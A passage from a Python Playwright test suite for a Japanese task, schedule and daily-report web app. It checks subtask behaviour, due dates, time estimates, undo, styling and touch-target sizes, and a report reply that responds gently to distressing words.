        self.assertTrue(page.evaluate("document.querySelector('#task-list li[data-id=a] .sub-bar').getBoundingClientRect().top < document.querySelector('#task-list li[data-id=a] .task-row').getBoundingClientRect().bottom"))
        # 押せる範囲は 44px 以上
        for sel in ("#task-list .sub-check", "#task-list .sub-bar", "#task-list .task-done-btn"):
            box = page.eval_on_selector(sel, "e => { const r = e.getBoundingClientRect(); return [r.width, r.height]; }")
            self.assertGreaterEqual(min(box) if sel != "#task-list .sub-bar" else box[1], 44, sel)

    def test_subtasks_open_one_parent_at_a_time(self):
        """ミニタスクを同時に開くのは1つ（D-134）。ほかの親を開くと、前に開いていた親はたたむ"""
        sub = lambda i: [{"id": f"s{i}", "title": f"小{i}", "done": False, "doneAt": None}]
        tasks = [{"id": k, "title": k, "due": None, "done": False, "createdAt": n, "subtasks": sub(n)} for n, k in enumerate("ab")]
        page = self.tasks_page(tasks=tasks)
        expanded = lambda: page.eval_on_selector_all("#task-list .sub-bar", "els => els.map(e => e.getAttribute('aria-expanded'))")
        page.click("#task-list li[data-id=a] .sub-bar")
        self.assertEqual(expanded(), ["true", "false"])
        page.click("#task-list li[data-id=b] .sub-bar")
        self.assertEqual(expanded(), ["false", "true"])
        self.assertEqual(page.eval_on_selector_all("#task-list .sub-title", "els => els.map(e => e.textContent)"), ["小1"])
        page.click("#task-list li[data-id=b] .sub-bar")
        self.assertEqual(expanded(), ["false", "false"])

    def test_parent_complete_finishes_subtasks_and_undo_restores(self):
        """親を完了にすると残りのミニタスクも済み。取り消すと元に戻る。日報へはミニタスクの名前を入れない（D-070）。"""
        subs = [{"id": "s1", "title": "下書き", "done": True, "doneAt": 5}, {"id": "s2", "title": "清書", "done": False, "doneAt": None}]
        tasks = [{"id": "a", "title": "手紙", "due": None, "done": False, "createdAt": 1, "toReport": True, "subtasks": subs}]
        page = self.tasks_page(tasks=tasks)
        page.click("#task-list li[data-id=a] .task-done-btn")
        page.wait_for_selector("#done-list li[data-id=a]", state="attached", timeout=3_000)
        t = json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]
        self.assertTrue(t["done"])
        self.assertEqual([x["done"] for x in t["subtasks"]], [True, True])
        self.assertEqual(t["subtasks"][0]["doneAt"], 5)
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.reports')"))["2026-11-09"]["tasks"], ["手紙"])
        page.click("#task-toast .undo")
        t = json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]
        self.assertFalse(t["done"])
        self.assertEqual([x["done"] for x in t["subtasks"]], [True, False])
        self.assertEqual(page.text_content("#task-list li[data-id=a] .sub-count"), "1/2")

    def test_report_mood_week(self):
        """日報の「これまで」の上に、直近7日の調子の印が出る（CR-G03）。"""
        reports = {"2026-11-08": {"mood": "good", "done": "a", "left": "", "tomorrow": "", "savedAt": 1},
                   "2026-11-06": {"mood": "tired", "done": "b", "left": "", "tomorrow": "", "savedAt": 1}}
        init = "localStorage.setItem('db.reports', %s)" % json.dumps(json.dumps(reports))
        page = self.clock_page(20, 0, "#report", init_script=init)
        page.wait_for_selector("#mood-week .mood-day", timeout=3_000)
        moods = page.eval_on_selector_all("#mood-week .mood-day", "els => els.map(e => e.dataset.mood || '')")
        self.assertEqual(moods, ["", "", "", "tired", "", "good", ""])  # 11/3〜11/9
        self.assertIn("11/8 元気", page.get_attribute("#mood-week", "aria-label"))

    # ---------- タスク画面（D-026 ①） ----------
    def tasks_page(self, hour=10, minute=0, day=9, tasks=None, size=(393, 852)):
        init = None
        if tasks is not None:
            init = "localStorage.setItem('db.tasks', %s)" % json.dumps(json.dumps(tasks))
        page = self.clock_page(hour, minute, "#tasks", day=day, init_script=init, size=size)
        page.wait_for_selector("#view-tasks", state="visible", timeout=3_000)
        return page

    def open_titles(self, page):
        return page.eval_on_selector_all("#task-list .task-title", "els => els.map(e => e.textContent)")

    def test_tasks_empty_state_shows_character_line(self):
        page = self.tasks_page()
        page.wait_for_function("document.getElementById('tasks-say-line').textContent !== '…'", timeout=3_000)
        self.assertTrue(page.is_visible("#tasks-say"))
        data = json.loads(FIXTURE_DIALOGUE.read_text(encoding="utf-8"))
        lines = data["screen_empty"]["conditions"][0]["lines"]
        self.assertIn(page.text_content("#tasks-say-line"), lines)
        self.assertTrue(page.is_hidden("#done-section"))

    def test_add_task_with_subtasks_from_the_start(self):
        """主のタスクを作るときに、ミニタスクも一緒に入れられる（D-092）。空の名前は保存しない。開き直すと空から"""
        page = self.tasks_page()
        page.click(ADD_NONE)
        self.assertEqual(page.text_content("#task-sub-count"), "0/10")
        page.fill("#task-title", "資料をまとめる")
        for name in ("下書き", "", "見直し"):
            page.click("#task-sub-add")
            page.fill("#task-subs li:last-child input", name)
        self.assertEqual(page.text_content("#task-sub-count"), "3/10")
        page.click("#task-subs li:nth-child(2) .task-del")  # 消せる
        self.assertEqual(page.text_content("#task-sub-count"), "2/10")
        page.click("#task-submit")
        t = json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]
        self.assertEqual([x["title"] for x in t["subtasks"]], ["下書き", "見直し"])
        self.assertEqual(len({x["id"] for x in t["subtasks"]}), 2)
        self.assertEqual(page.text_content("#task-list .sub-count"), "0/2")
        page.click(ADD_NONE)
        self.assertEqual(page.eval_on_selector_all("#task-subs li", "els => els.length"), 0)
        for _ in range(10):
            page.click("#task-sub-add")
        self.assertTrue(page.is_hidden("#task-sub-add"))  # 10個まで

    def test_task_estimate_and_plan_day(self):
        """見込み時間とやる日（D-105）：追加フォームでは「今日・明日・期限の日」、編集では日付も選べる。行に「◯にやる」「見込み」を出す"""
        page = self.tasks_page()  # 2026-11-09（月）
        page.click(ADD_NONE)
        self.assertEqual(page.eval_on_selector_all("#task-form .est-chips [aria-pressed=true]", "els => els.length"), 0)  # はじめは「なし」（D-125）
        self.assertEqual(page.eval_on_selector_all("#task-form .est-chips button", "els => els.map((e) => e.textContent)"), ["15分", "30分", "1時間"])
        self.assertEqual(page.get_attribute("#task-est-other", "placeholder"), "入力…")  # 4つめはそのまま分を入れる枠（D-127。帯に収まるよう短く D-132）
        self.assertTrue(page.is_visible("#task-est-other"))
        # 日にちの面（D-132）：やる日 → 期限 → くり返し の順の帯。日付は各帯の「日付…」で選ぶ（独立した欄はない）
        self.assertEqual(page.eval_on_selector_all("#task-form .date-panel .seg", "els => els.map((e) => [...e.classList].find((c) => c.endsWith('-chips')))"), ["plan-chips", "due-chips", "repeat-chips"])
        self.assertEqual(page.eval_on_selector_all("#task-form .plan-chips .chip", "els => els.map((e) => e.textContent)"), ["今日", "明日", "日付…", "決めない"])
        self.assertEqual(page.eval_on_selector_all("#task-form .due-chips .chip", "els => els.map((e) => e.textContent)"), ["今日", "明日", "日付…", "なし"])
        self.assertEqual(page.eval_on_selector_all("#task-form > label[for], #task-form .date-panel > label[for]", "els => els.map((e) => e.htmlFor)"), ["task-title"])
        page.fill("#task-due", "2026-11-14")
        page.dispatch_event("#task-due", "change")
        self.assertEqual(page.text_content("#task-form .due-chips .seg-date"), "11/14(土)")
        self.assertEqual(page.get_attribute("#task-form .due-chips [data-due=none]", "aria-pressed"), "false")
        page.click("#task-form .due-chips [data-due=none]")
        self.assertEqual(page.text_content("#task-form .due-chips .seg-date"), "日付…")
        for band in ("plan-chips", "due-chips", "prio-chips", "est-chips", "repeat-chips"):  # 帯は折り返さない1本（CR-F09）
            tops = page.eval_on_selector_all(f"#task-form .{band} > *", "els => [...new Set(els.map((e) => Math.round(e.getBoundingClientRect().top)))]")
            self.assertEqual(len(tops), 1, band)
        self.assertEqual(page.eval_on_selector("#task-sub-add", "e => getComputedStyle(e).borderTopStyle"), "dashed")  # ミニタスクを足すのは点線の欄
        self.assertNotEqual(page.eval_on_selector("#task-form", "e => getComputedStyle(e).backgroundColor"), "rgba(0, 0, 0, 0)")  # フォームに地の面
        self.assertEqual(page.get_attribute("#task-form .plan-chips [data-plan=none]", "aria-pressed"), "true")
        page.fill("#task-title", "資料")
        page.click("#task-form .due-chips .chip[data-due=tomorrow]")
        page.click("#task-form .est-chips [data-est='60']")
        page.click("#task-form .plan-chips [data-plan=today]")
        self.assertEqual(page.get_attribute("#task-form .due-chips .chip[data-due=tomorrow]", "aria-pressed"), "true")  # 期限の選びは変わらない
        page.click("#task-submit")
        t = json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]
        self.assertEqual([t["due"], t["estimate"], t["plan"]], ["2026-11-10", 60, "2026-11-09"])
        self.assertEqual(page.text_content("#task-list .task-due"), "明日まで ・ 今日やる")  # 見込み時間は見出しに出さない（D-107）
        # 編集：やる日を日付で選ぶ・見込みを変える
        page.click("#task-list .task-main")
        page.click("#task-act-edit")
        page.wait_for_selector("#task-edit", state="visible")
        self.assertEqual(page.get_attribute("#task-edit .est-chips [data-est='60']", "aria-pressed"), "true")
        self.assertEqual(page.input_value("#edit-plan-date"), "2026-11-09")
        page.fill("#edit-plan-date", "2026-11-12")
        page.dispatch_event("#edit-plan-date", "change")
        self.assertEqual(page.text_content("#task-edit .plan-chips .seg-date"), "11/12(木)")  # 帯の「日付…」に選んだ日を出す（D-132）
        self.assertIn("is-set", page.get_attribute("#task-edit .plan-chips .seg-date", "class"))
        self.assertEqual(page.eval_on_selector_all("#task-edit .plan-chips [aria-pressed=true]", "els => els.length"), 0)
        page.click("#task-edit .est-chips [data-est='30']")
        page.click("#task-edit .est-chips [data-est='30']")  # もう一度押すと「なし」
        self.assertEqual(page.eval_on_selector_all("#task-edit .est-chips [aria-pressed=true]", "els => els.length"), 0)
        page.fill("#edit-est-other", "90")  # 枠にそのまま分を入れる（別の行は開かない。D-127）
        self.assertIn("is-set", page.get_attribute("#task-edit .est-input", "class"))
        self.assertEqual(page.eval_on_selector_all("#task-edit .est-chips [aria-pressed=true]", "els => els.length"), 0)
        page.click("#task-edit .est-chips [data-est='30']")  # 決まった時間を押すと、入れた分は消える
        self.assertEqual(page.input_value("#edit-est-other"), "")
        self.assertNotIn("is-set", page.get_attribute("#task-edit .est-input", "class"))
        page.click("#task-edit-save")
        t = json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]
        self.assertEqual([t["estimate"], t["plan"]], [30, "2026-11-12"])
        # 編集し直すと、90分は「時間を入力」の枠に入って出る
        page.click("#task-list .task-main")
        page.click("#task-act-edit")
        page.fill("#edit-est-other", "90")
        page.click("#task-edit-save")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]["estimate"], 90)
        page.click("#task-list .task-main")
        page.click("#task-act-edit")
        self.assertEqual(page.input_value("#edit-est-other"), "90")
        self.assertIn("is-set", page.get_attribute("#task-edit .est-input", "class"))
        page.click("#task-edit .est-chips [data-est='30']")  # 30分に戻す
        page.click("#task-edit-save")
        self.assertEqual(json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]["estimate"], 30)
        self.assertEqual(page.text_content("#task-list .task-due"), "明日まで ・ 11/12(木)にやる")
        # 見込み時間はミニタスクを開いたときに出す（D-107）
        page.evaluate("""() => { const l = JSON.parse(localStorage.getItem('db.tasks')); l[0].subtasks = [{ id: 's', title: '下書き', done: false }]; localStorage.setItem('db.tasks', JSON.stringify(l)); Tasks.render(); }""")
        self.assertEqual(page.eval_on_selector_all("#task-list .sub-meta", "els => els.length"), 0)
        page.click("#task-list .sub-bar")
        self.assertEqual(page.text_content("#task-list .sub-meta"), "見込み 30分")
        # 予定の一覧：やる日に終日の予定として出す（期限の日には出さない。D-107）
        page.evaluate("location.hash = '#schedule'")
        rows = lambda d: [r[:2] for r in self.schedule_rows(page, d)]
        self.assertEqual(rows("2026-11-12")[0], ["タスク", "資料"])
        self.assertNotIn(["タスク", "資料"], rows("2026-11-10"))
        # 「決めない」に戻すと、やる日はなくなる（「期限の日」から名前を変えた。D-132）
        page.evaluate("location.hash = '#tasks'")
        page.click("#task-list .task-main")
        page.click("#task-act-edit")
        page.click("#task-edit .plan-chips [data-plan=none]")
        page.click("#task-edit-save")
        self.assertIsNone(json.loads(page.evaluate("localStorage.getItem('db.tasks')"))[0]["plan"])

    def test_add_task_with_due_chip_and_persist(self):
        page = self.tasks_page()
        page.click(ADD_NONE)
        self.assertTrue(page.is_visible("#task-form"))
        page.fill("#task-title", "資料を送る")
        page.click("#task-form .chip[data-due=tomorrow]")
        self.assertEqual(page.input_value("#task-due"), "2026-11-10")
        page.click("#task-submit")
        self.assertEqual(self.open_titles(page), ["資料を送る"])
        self.assertEqual(page.text_content("#task-list .task-due"), "明日まで")  # 日報へは表記しない（D-120）
        self.assertEqual(page.text_content("#tasks-say-line"), "残りはこれだけだ。一つずつ片づけろ。")  # 0件のときとは別の一言
        self.assertTrue(page.is_hidden("#task-form"))
        page.reload()
        page.wait_for_selector("#view-tasks", state="visible")
        self.assertEqual(self.open_titles(page), ["資料を送る"])

    def test_empty_title_is_not_added(self):
        page = self.tasks_page()
        page.click(ADD_NONE)
        page.fill("#task-title", "   ")
        page.click("#task-submit")
        self.assertIn("入力してください", page.text_content("#task-form-status"))
        self.assertEqual(self.open_titles(page), [])

    def test_open_tasks_sorted_by_due(self):
        tasks = [
            {"id": "a", "title": "期限なし", "due": None, "done": False, "createdAt": 1},
            {"id": "b", "title": "今日", "due": "2026-11-09", "done": False, "createdAt": 2},
            {"id": "c", "title": "期限切れ", "due": "2026-11-07", "done": False, "createdAt": 3},
            {"id": "d", "title": "来週", "due": "2026-11-16", "done": False, "createdAt": 4},
        ]
        page = self.tasks_page(tasks=tasks)
        self.assertEqual(self.open_titles(page), ["期限切れ", "今日", "来週", "期限なし"])
        dues = page.eval_on_selector_all("#task-list .task-due", "els => els.map(e => [e.textContent, e.classList.contains('overdue')])")
        self.assertEqual(dues[0], ["期限切れ（11/7(土)）", True])
        self.assertEqual(dues[1], ["今日まで", False])
        self.assertEqual(dues[2][0], "11/16(月)まで")

    def test_complete_and_undo(self):
        tasks = [{"id": "a", "title": "洗濯", "due": None, "done": False, "createdAt": 1}]
        page = self.tasks_page(tasks=tasks)
        page.click("#task-list .task-done-btn")
        page.wait_for_selector("#done-list li", state="attached", timeout=3_000)  # チェックの印が入るのを見せてから移る（D-039 ⑧）
        self.assertEqual(self.open_titles(page), [])
        self.assertEqual(page.text_content("#done-count"), "1")
        self.assertTrue(page.is_visible("#task-toast"))
        self.assertIn("完了にしました", page.text_content("#task-toast"))
        page.click("#task-toast .undo")
        self.assertEqual(self.open_titles(page), ["洗濯"])
        self.assertTrue(page.is_hidden("#done-section"))
        # 完了→未完了に戻す操作はトーストを出さない
        page.click("#task-list .task-done-btn")
        page.click("#done-section summary")
        page.click("#done-list .task-done-btn")
        self.assertEqual(self.open_titles(page), ["洗濯"])
        self.assertTrue(page.is_hidden("#task-toast"))

    def test_delete_and_undo_restores_position(self):
        tasks = [{"id": k, "title": k, "due": None, "done": False, "createdAt": i} for i, k in enumerate(["一", "二", "三"])]
        page = self.tasks_page(tasks=tasks)
        page.click("#task-list li[data-id='二'] .task-main")
        page.click("#task-act-delete")
        self.assertEqual(page.text_content("#confirm-text"), "「二」を削除しますか？")
        self.assertEqual(self.open_titles(page), ["一", "二", "三"])  # 確認するまで消えない
        page.click("#confirm-cancel")
        self.assertTrue(page.is_hidden("#confirm"))
        self.assertEqual(self.open_titles(page), ["一", "二", "三"])
        page.click("#task-list li[data-id='二'] .task-main")
        page.click("#task-act-delete")
        page.click("#confirm-ok")
        page.wait_for_selector("#task-toast", state="visible", timeout=3_000)  # 確認の結果は非同期で届く
        self.assertEqual(self.open_titles(page), ["一", "三"])
        self.assertIn("削除しました", page.text_content("#task-toast"))
        page.click("#task-toast .undo")
        self.assertEqual(self.open_titles(page), ["一", "二", "三"])
        page.click("#task-list li[data-id='三'] .task-main")
        page.click("#task-act-delete")
        page.click("#confirm-ok")
        page.wait_for_selector("#task-toast", state="visible", timeout=3_000)  # 確認の結果は非同期で届く
        page.clock.run_for(5_100)
        self.assertTrue(page.is_hidden("#task-toast"))
        stored = json.loads(page.evaluate("localStorage.getItem('db.tasks')"))
        self.assertEqual([t["title"] for t in stored], ["一", "二"])

    def test_tasks_line_follows_situation(self):
        def task(i, due):
            return {"id": str(i), "title": f"t{i}", "due": due, "done": False, "createdAt": i}
        page = self.tasks_page(tasks=[task(1, "2026-11-08"), task(2, "2026-11-09"), task(3, None)])
        page.wait_for_function("document.getElementById('tasks-say-line').textContent !== '…'", timeout=3_000)
        self.assertEqual(page.text_content("#tasks-say-line"), "期限を過ぎたものがある。やるか、期限を引き直すか決めろ。")
        page.click("#task-list li[data-id='1'] .task-done-btn")  # 期限切れを完了にする → 今日までが残る
        page.wait_for_function("document.getElementById('tasks-say-line').textContent.startsWith('今日まで')", timeout=3_000)
        self.assertEqual(page.text_content("#tasks-say-line"), "今日までのものがある。先にそっちだ。")
        page.click("#task-list li[data-id='2'] .task-done-btn")
        page.wait_for_function("document.getElementById('tasks-say-line').textContent.startsWith('残り')", timeout=3_000)
        page.click("#task-list li[data-id='3'] .task-done-btn")  # 全部終わったら 0件のときの一言
        lines = json.loads(FIXTURE_DIALOGUE.read_text(encoding="utf-8"))["screen_empty"]["conditions"][0]["lines"]
        page.wait_for_function("lines => lines.includes(document.getElementById('tasks-say-line').textContent)", arg=lines, timeout=3_000)

    def test_done_tasks_show_a_week_and_are_kept_for_90_days(self):
        """完了したタスク：タスクの画面には7日分だけ出す（D-031）。予定の画面で見返せるように90日残し、そのあと消す（D-216）"""
        def ms(day, hour=12):
            return int(datetime(2026, 11, day, hour, 0, 0).timestamp() * 1000)
        tasks = [
            {"id": "old", "title": "先週", "due": None, "done": True, "doneAt": ms(2, 23), "createdAt": 1, "plan": "2026-11-02"},   # 11/2 完了 → 11/9 には一覧に出ない
            {"id": "night", "title": "深夜", "due": None, "done": True, "doneAt": ms(3, 3), "createdAt": 2},   # 11/3 の3時＝11/2 の分（朝4時区切り。D-034）→ 出ない
            {"id": "keep", "title": "七日目", "due": None, "done": True, "doneAt": ms(3, 4), "createdAt": 2},  # 11/3 完了 → 11/9 はまだ出る
            {"id": "nodate", "title": "日付なし", "due": None, "done": True, "createdAt": 3},                  # 完了日なし → 今日完了した扱い
            {"id": "open", "title": "未完了", "due": "2026-10-01", "done": False, "createdAt": 4},              # 未完了は古くても消さない
            {"id": "d89", "title": "89日前", "due": None, "done": True, "doneAt": ms(9) - 89 * 86_400_000, "createdAt": 5},
            {"id": "d90", "title": "90日前", "due": None, "done": True, "doneAt": ms(9) - 90 * 86_400_000, "createdAt": 6},
        ]
        page = self.tasks_page(tasks=tasks)
        stored = {t["id"]: t for t in json.loads(page.evaluate("localStorage.getItem('db.tasks')"))}
        self.assertEqual(sorted(stored), ["d89", "keep", "night", "nodate", "old", "open"])
        shown = lambda: sorted(page.eval_on_selector_all("#done-list li", "els => els.map((e) => e.dataset.id)"))
        self.assertEqual(shown(), ["keep", "nodate"])
        self.assertAlmostEqual(stored["nodate"]["doneAt"], ms(9, 10), delta=5_000)
        self.assertEqual(page.text_content("#done-count"), "2")
        page.click("#done-section summary")
        self.assertIn("11/3(火) に完了", page.text_content("#done-list li[data-id=keep]"))
        self.assertEqual(page.text_content("#done-section .note"), "ここに出るのは1週間分です。予定の画面には90日間残り、そのあと自動で消えます。")
        page.clock.fast_forward(14 * 3600_000 + 60_000)  # 0:01。朝4時まではまだ 11/9 の続き
        page.evaluate("Tasks.render()")
        self.assertEqual(shown(), ["keep", "nodate"])
        page.clock.fast_forward(4 * 3600_000)  # 4:01。11/10 になり、11/3 完了のものも一覧から外れる
        page.evaluate("Tasks.render()")
        self.assertEqual([shown(), page.text_content("#done-count")], [["nodate"], "1"])
        self.assertEqual(sorted(t["id"] for t in json.loads(page.evaluate("localStorage.getItem('db.tasks')"))), ["keep", "night", "nodate", "old", "open"])  # 89日前は90日になって消えた
        page.evaluate("location.hash = '#schedule'")  # 一覧から外れたものも、予定には残る
        page.click("#schedule-mode-month")
        page.click("#cal-grid .cal-cell[data-date='2026-11-02']")
        self.assertEqual(page.eval_on_selector_all("#cal-day-list .task-due.done .schedule-title", "els => els.map((e) => e.textContent)"), ["先週"])

    def test_tasks_screen_gold_fill_and_touch_sizes(self):
        """金の塗りは、フォームを閉じている間はなし、開くと「追加」の1つだけ（D-070 案B、CR-F12）"""
        tasks = [{"id": "a", "title": "とても長いタスクの名前" * 4, "due": "2026-11-09", "done": False, "createdAt": 1,
                  "subtasks": [{"id": "s", "title": "小さいやつ" * 6, "done": False, "doneAt": None}]}]
        page = self.tasks_page(tasks=tasks, size=(375, 667))
        golds = """() => [...document.querySelectorAll('#view-tasks *')]
          .filter((e) => e.getClientRects().length && getComputedStyle(e).backgroundColor === 'rgb(232, 196, 92)')
          .map((e) => e.id || e.className)"""
        self.assertEqual(page.evaluate(golds), [])
        page.click("#task-list li[data-id=a] .sub-bar")
        h = page.eval_on_selector("#task-list .task-main", "e => e.getBoundingClientRect().height")
        self.assertGreaterEqual(h, 52)
        for sel in (".task-done-btn", ".prio-tag", ".add-slot", ".add-plus", ".sub-add-btn", ".sub-check"):
            box = page.eval_on_selector("#task-list " + sel, "e => { const r = e.getBoundingClientRect(); return [r.width, r.height]; }")
            self.assertGreaterEqual(min(box), 44, sel)
        self.assertLessEqual(page.evaluate("document.documentElement.scrollWidth"), 375)  # 長い名前でも横にはみ出さない
        page.click(ADD_NONE)
        self.assertGreaterEqual(page.eval_on_selector("#task-title", "e => parseFloat(getComputedStyle(e).fontSize)"), 16)
        self.assertEqual(page.evaluate(golds), ["task-submit"])
        page.click("#task-cancel")
        page.click("#task-list li[data-id=a] .task-main")
        for sel in ("#task-act-edit", "#task-act-delete", "#task-actions-close"):
            self.assertGreaterEqual(page.eval_on_selector(sel, "e => e.getBoundingClientRect().height"), 44, sel)
        page.click("#task-act-edit")
        page.wait_for_selector("#task-edit", state="visible")
        gold_in_edit = page.evaluate("""() => [...document.querySelectorAll('#task-edit *')]
          .filter((e) => e.getClientRects().length && getComputedStyle(e).backgroundColor === 'rgb(232, 196, 92)').map((e) => e.id)""")
        self.assertEqual(gold_in_edit, ["task-edit-save"])
        page.wait_for_function("document.getElementById('task-edit').getAnimations().every((a) => a.playState === 'finished')", timeout=3_000)  # せり上がり（D-136）が終わってから測る
        r = page.evaluate("""() => { const b = document.getElementById('task-edit-save').getBoundingClientRect(); return [b.bottom, innerHeight]; }""")
        self.assertLessEqual(r[0], r[1])  # 「保存」はシートの下に貼り付いて見える

    def test_task_toast_fits_on_small_screen(self):
        tasks = [{"id": "a", "title": "とても長いタスクの名前を入れておく", "due": None, "done": False, "createdAt": 1}]
        page = self.tasks_page(tasks=tasks, size=(375, 667))
        page.click("#task-list .task-done-btn")
        undo_h = page.eval_on_selector("#task-toast .undo", "e => e.getBoundingClientRect().height")
        self.assertGreaterEqual(undo_h, 44)
        self.assertEqual(page.eval_on_selector("#task-toast .undo", "e => getComputedStyle(e).whiteSpace"), "nowrap")

    def test_task_form_buttons_visible_after_open(self):
        page = self.tasks_page(tasks=[{"id": k, "title": k, "due": None, "done": False, "createdAt": i} for i, k in enumerate("あいうえおかきくけこさしすせそ")])
        page.click(ADD_NONE)
        r = page.evaluate("""() => { const b = document.getElementById('task-submit').getBoundingClientRect();
          const tb = document.querySelector('.tabbar').getBoundingClientRect(); return [b.bottom, tb.top]; }""")
        self.assertLessEqual(r[0], r[1])

    def test_task_form_opens_in_view_from_last_slot(self):
        """タスクが多くても、下の欄から開いたフォームの「追加」はタブバーに隠れない（D-070）"""
        tasks = [{"id": k, "title": k, "due": None, "done": False, "createdAt": i} for i, k in enumerate("あいうえおかきくけこさしすせそ")]
        for size in ((393, 852), (375, 667)):
            page = self.tasks_page(tasks=tasks, size=size)
            page.click(ADD_NONE)
            page.wait_for_timeout(400)
            r = page.evaluate("""() => { const b = document.getElementById('task-title').getBoundingClientRect();
              const tb = document.querySelector('.tabbar').getBoundingClientRect(); return [b.top, b.bottom, tb.top]; }""")
            self.assertGreaterEqual(r[0], 0, size)
            self.assertLessEqual(r[1], r[2], size)

    def test_focused_field_has_single_gold_ring(self):
        """選んでいる入力欄は金の縁＋外側 1px の 1 本の輪。離れた外側の輪（outline）は重ねない（D-064 ⑤、CR-F01, P2-04）"""
        page = self.tasks_page()
        page.click(ADD_NONE)
        page.click("#task-title")
        st = page.eval_on_selector("#task-title", "e => { const s = getComputedStyle(e); return [s.outlineStyle, s.borderTopColor, s.boxShadow]; }")
        self.assertEqual(st[0], "none")
        self.assertEqual(st[1], "rgb(232, 196, 92)")
        self.assertIn("rgb(232, 196, 92)", st[2])

    def test_every_screen_heading_has_gold_line(self):
        """設定・通知とデータの見出しの下にも、ほかの画面と同じ金の線（D-064 ⑥、CR-F05）"""
        page = self.clock_page(10, 0)
        for view in ("schedule", "tasks", "timer", "report", "settings", "system"):
            page.evaluate(f"location.hash = '#{view}'")
            page.wait_for_selector(f"#view-{view}", state="visible")
            line = page.evaluate(f"""() => {{ const h = document.querySelector('#view-{view} > h1'); const sub = document.querySelector('#view-{view} > :is(.sub-header, .schedule-head)');
              return h ? getComputedStyle(h, '::after').backgroundImage : getComputedStyle(sub).backgroundImage; }}""")
            self.assertIn("linear-gradient", line, view)
            self.assertIn("rgba(232, 196, 92, 0.55)", line, view)

    def test_no_rounded_buttons_anywhere(self):
        """角丸のボタンを残さない。初期設定の主ボタンと通知とデータの「通知を有効にする」も斜めの角の主ボタン（D-064 ⑦、CR-S01, CR-S03）"""
        html = (APP_DIR / "index.html").read_text(encoding="utf-8")
        self.assertEqual(re.findall(r"<button(?![^>]*class=)[^>]*>", html), [])  # 部品の形の付いていない素のボタンがない
        page = self.new_page(permissions=["notifications"])
        page.goto(self.base + "index.html?mode=standalone")  # 未設定：はじめに
        page.wait_for_selector("#setup-start", state="visible")
        st = page.eval_on_selector("#setup-start", "e => [getComputedStyle(e).borderRadius, getComputedStyle(e).clipPath]")
        self.assertEqual(st[0], "0px")
        self.assertIn("polygon", st[1])
        page = self.clock_page(10, 0, "#system")
        page.wait_for_selector("#view-system", state="visible")
        st = page.eval_on_selector("#enable-push", "e => [getComputedStyle(e).borderRadius, getComputedStyle(e).clipPath]")
        self.assertEqual(st[0], "0px")
        self.assertIn("polygon", st[1])

    def test_system_fields_are_not_black_holes(self):
        """通知とデータの入力欄も、ほかの画面と同じ「地より少し明るい面」。最奥の黒にしない（D-064 ⑦、CR-F01）"""
        page = self.clock_page(10, 0, "#system")
        page.wait_for_selector("#view-system", state="visible")
        want = page.eval_on_selector("#sync-url", "e => { const i = document.createElement('input'); e.after(i); const v = getComputedStyle(i).backgroundColor; i.remove(); return v; }")
        self.assertEqual(want, "rgba(244, 241, 232, 0.05)")
        for sel in ("#push-invite", "#sync-url", "#sync-token"):
            self.assertEqual(page.eval_on_selector(sel, "e => getComputedStyle(e).backgroundColor"), want, sel)

    def test_settings_more_toggle_is_44px(self):
        """設定の「詳しく」は幅も高さも 44px 以上（D-064 ⑦、CR-A02）"""
        for size in ((393, 852), (375, 667)):
            page = self.clock_page(10, 0, "#settings", size=size)
            for view in self.SET_VIEWS:
                page.evaluate("v => { location.hash = '#' + v; }", view)
                page.wait_for_selector(f"#view-{view}", state="visible")
                boxes = page.eval_on_selector_all(f"#view-{view} .more summary", "els => els.map(e => [e.getBoundingClientRect().width, e.getBoundingClientRect().height])")
                self.assertTrue(boxes)
                for w, h in boxes:
                    self.assertGreaterEqual(w, 44, (size, view))
                    self.assertGreaterEqual(h, 44, (size, view))

    # ---------- 日報画面（D-026 ②, D-027） ----------
    def report_page(self, hour=21, minute=0, day=9, reports=None, size=(393, 852)):
        # 週報を使える端末として開く
        init = "localStorage.setItem('push.device', JSON.stringify({ id: 'tok', secret: '123', weekly: true, consent: 3 }));"
        if reports is not None:
            init += "localStorage.setItem('db.reports', %s)" % json.dumps(json.dumps(reports))
        page = self.clock_page(hour, minute, "#report", day=day, init_script=init, size=size)
        page.wait_for_selector("#view-report", state="visible", timeout=3_000)
        return page

    def test_report_save_and_reload(self):
        page = self.report_page()
        self.assertEqual(page.text_content("#report-date"), "11月9日(月)")
        page.click("#report-form .mood[data-mood=tired]")
        page.fill("#report-log", "資料を送った\n洗濯した")
        page.fill("#report-memo", "請求書を確認する")
        page.click("#report-save")
        self.assertEqual(page.text_content("#report-status"), "保存済み（21:00）")
        self.assertEqual(page.text_content("#report-save"), "更新する")
        page.wait_for_selector("#report-reply", state="visible", timeout=3_000)
        self.assertEqual(page.text_content("#report-reply-line"), "記録した。疲れているなら、今日は早めに休め。")
        stored = json.loads(page.evaluate("localStorage.getItem('db.reports')"))["2026-11-09"]
        self.assertEqual((stored["mood"], stored["log"], stored["memo"]), ("tired", "資料を送った\n洗濯した", "請求書を確認する"))  # 欄は D-149・D-244
        page.reload()
        page.wait_for_selector("#view-report", state="visible")
        self.assertEqual(page.input_value("#report-memo"), "請求書を確認する")
        self.assertEqual(page.get_attribute("#report-form .mood[data-mood=tired]", "aria-pressed"), "true")

    def test_report_asks_about_heavy_words(self):
        """つらい言葉（D-260）：保存したら、いつもの返事の代わりに聞く。1日1回まで。答えなくても「相談できる所」は残す"""
        ask = "……『消えたい』と書いてあるな。本当に、そういう気持ちなのか。"
        stored = lambda p: json.loads(p.evaluate("localStorage.getItem('db.reports')"))["2026-11-09"]
        state = lambda p: [p.is_visible("#report-reply"), p.is_visible("#report-ask"), p.is_visible("#report-help")]
        def write(feel="恥ずかしくて消えたい", **kw):
            page = self.report_page(**kw)
            page.fill("#report-feel", feel)
            page.click("#report-form .mood[data-mood=good]")
            page.click("#report-save")
            page.wait_for_selector("#report-reply", state="visible", timeout=3_000)
            return page
        page = write("静かに終わった")  # ない日は、いつもの返事
        self.assertEqual((page.text_content("#report-reply-line"), state(page)), ("記録した。明日はそこから始めればいい。", [True, False, False]))
